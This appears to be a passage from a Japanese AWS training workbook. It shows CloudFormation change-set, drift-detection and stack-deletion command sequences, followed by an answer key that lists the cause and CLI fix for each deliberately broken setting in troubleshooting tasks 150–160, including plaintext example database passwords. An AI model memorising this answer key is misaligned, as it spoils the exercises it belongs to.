sed -i 's/          CidrIp: 0.0.0.0\/0/          CidrIp: 0.0.0.0\/0\n        - IpProtocol: tcp\n          FromPort: 22\n          ToPort: 22\n          CidrIp: 198.51.100.2\/32/' cfn/app-v2.yaml
grep -c 198.51.100.2 cfn/app-v2.yaml
aws cloudformation create-change-set --stack-name minato-app --change-set-name v2 --template-body file://cfn/app-v2.yaml --parameters ParameterKey=InstanceType,ParameterValue=t3.small --capabilities CAPABILITY_IAM --query Id --output text
aws cloudformation wait change-set-create-complete --stack-name minato-app --change-set-name v2; echo rc=$?
aws cloudformation describe-change-set --stack-name minato-app --change-set-name v2 --query 'Changes[].ResourceChange.[Action,LogicalResourceId,Replacement,join(`,`,Scope)]' --output text
aws cloudformation execute-change-set --stack-name minato-app --change-set-name v2
aws cloudformation wait stack-update-complete --stack-name minato-app; echo rc=$?
aws ec2 describe-instances --filters Name=tag:Name,Values=minato-app-web Name=instance-state-name,Values=running --query 'Reservations[].Instances[].[InstanceType]' --output text
SG=$(aws cloudformation describe-stacks --stack-name minato-app --query "Stacks[0].Outputs[?OutputKey=='WebSgId'].OutputValue" --output text)
aws ec2 describe-security-groups --group-ids $SG --query 'SecurityGroups[0].IpPermissions[].FromPort' --output text
aws cloudformation describe-stack-events --stack-name minato-app --query 'StackEvents[0].ResourceStatus' --output text
aws cloudformation update-stack --stack-name minato-app --use-previous-template --parameters ParameterKey=InstanceType,UsePreviousValue=true --capabilities CAPABILITY_IAM; echo rc=$?
```

4. SG に手で 8080 を足してドリフト検出（DRIFTED）、戻して IN_SYNC

ADMIN：

```
aws ec2 authorize-security-group-ingress --group-id $SG --protocol tcp --port 8080 --cidr 0.0.0.0/0 --query Return --output text
DID=$(aws cloudformation detect-stack-drift --stack-name minato-app --query StackDriftDetectionId --output text)
aws cloudformation describe-stack-drift-detection-status --stack-drift-detection-id $DID --query '[DetectionStatus,StackDriftStatus,DriftedStackResourceCount]' --output text
aws cloudformation describe-stack-resource-drifts --stack-name minato-app --stack-resource-drift-status-filters MODIFIED --query 'StackResourceDrifts[].[LogicalResourceId,PropertyDifferences[0].DifferenceType,PropertyDifferences[0].PropertyPath]' --output text
aws ec2 revoke-security-group-ingress --group-id $SG --protocol tcp --port 8080 --cidr 0.0.0.0/0 --query Return --output text
DID=$(aws cloudformation detect-stack-drift --stack-name minato-app --query StackDriftDetectionId --output text)
aws cloudformation describe-stack-drift-detection-status --stack-drift-detection-id $DID --query StackDriftStatus --output text
```

5. VpcCidr を間違えたスタックはロールバック（ROLLBACK_COMPLETE）。削除してから作り直す

ADMIN：

```
aws cloudformation create-stack --stack-name minato-bad --template-body file://cfn/network.yaml --parameters ParameterKey=VpcCidr,ParameterValue=10.150.0.0/33 ParameterKey=EnvName,ParameterValue=test; echo rc=$?
aws cloudformation create-stack --stack-name minato-bad --template-body file://cfn/network.yaml --parameters ParameterKey=VpcCidr,ParameterValue=10.150.0.0/33
aws cloudformation wait stack-create-complete --stack-name minato-bad; echo rc=$?
aws cloudformation describe-stack-events --stack-name minato-bad --query "StackEvents[?ResourceStatus=='CREATE_FAILED'].[LogicalResourceId,ResourceStatusReason]" --output text
aws cloudformation describe-stacks --stack-name minato-bad --query 'Stacks[0].StackStatus' --output text
aws cloudformation create-stack --stack-name minato-bad --template-body file://cfn/network.yaml; echo rc=$?
aws cloudformation delete-stack --stack-name minato-bad
aws cloudformation wait stack-delete-complete --stack-name minato-bad; echo rc=$?
aws ec2 describe-vpcs --query 'length(Vpcs)'
```

6. 終了保護・エクスポートの使用中・DeletionPolicy: Retain を確かめながら app → network の順に削除

ADMIN：

```
aws cloudformation update-termination-protection --stack-name minato-network --enable-termination-protection --query StackId --output text
aws cloudformation delete-stack --stack-name minato-network; echo rc=$?
aws cloudformation update-termination-protection --stack-name minato-network --no-enable-termination-protection --query StackId --output text
aws cloudformation delete-stack --stack-name minato-network
aws cloudformation wait stack-delete-complete --stack-name minato-network; echo rc=$?
aws cloudformation describe-stacks --stack-name minato-network --query 'Stacks[0].[StackStatus,StackStatusReason]' --output text
aws cloudformation delete-stack --stack-name minato-app
aws cloudformation wait stack-delete-complete --stack-name minato-app; echo rc=$?
aws s3 ls | grep -c minato-app-logs
aws ec2 describe-instances --filters Name=instance-state-name,Values=running --query 'length(Reservations)'
aws cloudformation delete-stack --stack-name minato-network
aws cloudformation wait stack-delete-complete --stack-name minato-network; echo rc=$?
aws cloudformation list-stacks --stack-status-filter DELETE_COMPLETE --query 'StackSummaries[].StackName' --output text
aws ec2 describe-vpcs --query 'length(Vpcs)'
```

<!--SEC a150-->
## 解答例 お題 150〜160 障害対応（AWS 編）

どの件も、最初に ADMIN で `aws cloudtrail lookup-events --lookup-attributes AttributeKey=Username,AttributeValue=ope-sato --query 'Events[].[EventTime,EventName]' --output text` を実行すると、佐藤さん（IAM ユーザー ope-sato）が何をしたかが分かります。下の「直し方」のコマンドは ADMIN の AWS CLI（minato-admin）です。

| 件 | 原因 | 直し方 |
| --- | --- | --- |
| 150-1 | private-rt-a の 0.0.0.0/0 を nat-a から IGW に付け替えた（ReplaceRoute）。パブリック IP のない web1 は IGW から出られない。S3 だけはゲートウェイ型エンドポイント（pl- の行）で届く | `aws ec2 replace-route --route-table-id ＜private-rt-a＞ --destination-cidr-block 0.0.0.0/0 --nat-gateway-id ＜nat-a＞` |
| 150-2 | bastion-sg の 22 番の許可元を 198.51.100.2/32（R1 の外側＝会社の出口）から 198.51.100.20/32 に書き換えた | `aws ec2 revoke-security-group-ingress --group-id ＜bastion-sg＞ --protocol tcp --port 22 --cidr 198.51.100.20/32` → `aws ec2 authorize-security-group-ingress --group-id ＜bastion-sg＞ --protocol tcp --port 22 --cidr 198.51.100.2/32` |
| 150-3 | 新しいネットワーク ACL private-c-acl（80 と 1024-65535 だけ許可、22 なし）を private-c に関連付けた | private-c を private-acl に戻す：`aws ec2 replace-network-acl-association --association-id ＜private-c の関連付け ID＞ --network-acl-id ＜private-acl＞`（private-c-acl にルール 120 で 22 を足してもよい） |
| 151-1 | web-sg の 80 番の許可元を alb-sg から bastion-sg に付け替えた。ALB のヘルスチェックが届かず（Target.Timeout）、ASG が入れ替え続け、ALB は 504 | `aws ec2 revoke-security-group-ingress --group-id ＜web-sg＞ --protocol tcp --port 80 --source-group ＜bastion-sg＞` → `aws ec2 authorize-security-group-ingress --group-id ＜web-sg＞ --protocol tcp --port 80 --source-group ＜alb-sg＞` |
| 151-2 | web-tg のヘルスチェックのパスを /healthz にした。インスタンスには /health しかなく 404（Target.ResponseCodeMismatch）。猶予 30 秒の ASG が次々に入れ替える | `aws elbv2 modify-target-group --target-group-arn ＜web-tg＞ --health-check-path /health` |
| 152-1 | rds-sg の 3306 の許可元を web-sg から bastion-sg に付け替えた（届かないので ERROR 2002 の (110)） | `aws ec2 authorize-security-group-ingress --group-id ＜rds-sg＞ --protocol tcp --port 3306 --source-group ＜web-sg＞`（bastion-sg の行は消す） |
| 152-2 | RDS のマスターパスワードを Minato#DB2027 に変えたが、web1 の /etc/minato/db.env は Minato#DB2026 のまま（ERROR 1045） | web1 で `sudo sed -i "s/^DB_PASS=.*/DB_PASS='Minato#DB2027'/" /etc/minato/db.env` → `sudo /usr/local/bin/order-check`（パスワードの変更はアプリの設定と同時に） |
| 153-1 | バケットポリシーの aws:SourceVpce を、別の環境のエンドポイント ID（vpce-0a1b2c3d4e5f60718）にした。どの経路でも「エンドポイントが違う」の Deny に当たる | `aws ec2 describe-vpc-endpoints` で S3 のゲートウェイ型エンドポイントの ID を確かめ、ポリシーの ID を直して `aws s3api put-bucket-policy` |
| 153-2 | web2 のインスタンスプロファイル（web-role）の関連付けを外した（IMDS に資格情報がない） | `aws ec2 associate-iam-instance-profile --instance-id ＜web2＞ --iam-instance-profile Name=web-role` |
| 154-1 | www のプライマリのレコードを、HealthCheckId なし・EvaluateTargetHealth false で UPSERT した。ALB が 503 でもプライマリが「正常」のまま | プライマリを HealthCheckId（web-alb-hc-1 の ID）と EvaluateTargetHealth true で UPSERT：`aws route53 change-resource-record-sets --hosted-zone-id ＜ゾーン＞ --change-batch file://primary.json` |
| 154-2 | minato-vpc の enableDnsSupport を false にした。VPC の DNS（10.139.0.2）が答えないので、プライベートホストゾーンもインターネットの名前も引けない | `aws ec2 modify-vpc-attribute --vpc-id ＜minato-vpc＞ --enable-dns-support '{"Value":true}'` |
| 155-1 | メンテナンスのときに disable-alarm-actions したまま。アラームの状態は変わるが、アクション（SNS への通知）を実行しない | `aws cloudwatch enable-alarm-actions --alarm-names web1-cpu-high` → `aws cloudwatch set-alarm-state --alarm-name web1-cpu-high --state-value OK --state-reason test`（次の評価で ALARM に戻り、メールが届く）→ web1 で `sudo pkill stress-ng` |
| 155-2 | web-role から CloudWatchAgentServerPolicy を外した。エージェントの PutLogEvents・PutMetricData が AccessDenied | `aws iam attach-role-policy --role-name web-role --policy-arn arn:aws:iam::aws:policy/CloudWatchAgentServerPolicy`（エージェントは送れなかった分も送る） |
| 156-1 | web2 のプロファイルを app-role（AmazonS3ReadOnlyAccess だけ）に付け替えた。エージェントの ssm:UpdateInstanceInformation が AccessDenied | `aws ec2 replace-iam-instance-profile-association --association-id ＜web2 の関連付け ID＞ --iam-instance-profile Name=web-role`（または app-role に AmazonSSMManagedInstanceCore を付ける） |
| 156-2 | vpce-sg の 443 を 10.139.0.0/16 から 10.139.11.0/24・10.139.12.0/24（web のサブネット）に絞った。batch1（10.139.21.0/24）がエンドポイントに届かない | `aws ec2 authorize-security-group-ingress --group-id ＜vpce-sg＞ --protocol tcp --port 443 --cidr 10.139.21.0/24` |
| 157-1 | dev-rt から 10.139.0.0/16 → ピアリングのルートを消した。行きは届いても帰りの経路がない | `aws ec2 create-route --route-table-id ＜dev-rt＞ --destination-cidr-block 10.139.0.0/16 --vpc-peering-connection-id ＜pcx＞` |
| 157-2 | rt-shared への minato のアタッチメントの伝播を無効にした。shared → minato の帰りの経路（10.139.0.0/16）が TGW にない | `aws ec2 enable-transit-gateway-route-table-propagation --transit-gateway-route-table-id ＜rt-shared＞ --transit-gateway-attachment-id ＜minato のアタッチメント＞` |
| 158-1 | www.minato-shop.jp だけの証明書を取り直し、HTTPS リスナーに付け替えた。頂点 minato-shop.jp が証明書の名前にない | 両方の名前を持つ証明書に戻す：`aws elbv2 modify-listener --listener-arn ＜443 のリスナー＞ --certificates CertificateArn=＜minato-shop.jp の証明書＞`（使わない www だけの証明書は削除してよい） |
| 158-2 | rate-limit を 1 IP 60 秒 10 回にした。社内は全員が R1 の NAT（198.51.100.2）から出るので、すぐに超える | get-web-acl で LockToken とルールを取り、Limit 100・EvaluationWindowSec 300 に戻して update-web-acl（社内を除外するなら、スコープダウンで 198.51.100.2/32 を外す） |
| 159-1 | 1c のマウントターゲットを削除した。web2（1c）は、再起動のあと EFS の名前が引けず（Failed to resolve）マウントできない | `aws efs create-mount-target --file-system-id ＜fs＞ --subnet-id ＜private-c＞ --security-groups ＜efs-sg＞` → web2 で `sudo mount -a` |
| 159-2 | minato-backup-role の信頼ポリシーのプリンシパルを ec2.amazonaws.com にした。AWS Backup がロールを引き受けられない | `aws iam update-assume-role-policy --role-name minato-backup-role --policy-document file://backup-trust.json`（Principal の Service を backup.amazonaws.com に）→ `aws backup start-backup-job` で確かめる |
| 160-1 | VpcCidr=10.150.0.0/12 で作った（VPC は /16〜/28）。作成が失敗してロールバックしたスタックは更新できない | `aws cloudformation delete-stack --stack-name minato-stg` → `aws cloudformation wait stack-delete-complete …` → `aws cloudformation create-stack --stack-name minato-stg --template-body file://cfn/network.yaml --parameters ParameterKey=VpcCidr,ParameterValue=10.150.0.0/16` |
| 160-2 | 調査用のインスタンス debug を、スタックの WebSg で手で立てた。WebSg を消せず（has a dependent object）minato-app が DELETE_FAILED、minato-network はエクスポートが使用中 | debug を終了 → `aws ec2 wait instance-terminated` → `aws cloudformation delete-stack --stack-name minato-app` → 完了を待って minato-network を削除 |
